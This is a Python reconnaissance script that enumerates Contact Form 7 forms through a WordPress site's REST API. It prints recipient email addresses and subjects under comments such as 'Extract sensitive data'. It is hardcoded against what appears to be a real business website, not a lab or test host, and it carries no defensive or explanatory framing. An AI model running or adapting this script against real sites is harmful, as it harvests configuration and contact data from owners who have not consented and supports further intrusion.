#!/usr/bin/env python3
"""
Extract Contact Form 7 submissions and data
"""

import requests
import json
import re

class ContactFormExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.forms = []
        
    def extract_forms(self):
        """Extract Contact Form 7 forms and submissions"""
        
        # Get all forms
        try:
            response = self.session.get(f"{self.base_url}/wp-json/contact-form-7/v1/contact-forms")
            if response.status_code == 200:
                forms_data = response.json()
                
                for form in forms_data:
                    form_id = form.get('id')
                    form_title = form.get('title')
                    
                    print(f"[+] Form: {form_title} (ID: {form_id})")
                    
                    # Get form details
                    detail_response = self.session.get(
                        f"{self.base_url}/wp-json/contact-form-7/v1/contact-forms/{form_id}"
                    )
                    
                    if detail_response.status_code == 200:
                        form_details = detail_response.json()
                        
                        # Extract form fields
                        fields = form_details.get('fields', [])
                        email = form_details.get('email', {})
                        
                        # Extract email addresses
                        if 'recipient' in email:
                            print(f"    Recipient: {email['recipient']}")
                        
                        # Extract sensitive data
                        if 'subject' in email:
                            print(f"    Subject: {email['subject']}")
                        
                        self.forms.append({
                            'id': form_id,
                            'title': form_title,
                            'details': form_details
                        })
                        
        except Exception as e:
            print(f"[-] Error extracting forms: {e}")
        
        return self.forms

# Execute extraction
extractor = ContactFormExtractor("https://www.tysons.co.ke/properties")
forms = extractor.extract_forms()

print(f"\n[+] Total Forms Found: {len(forms)}")
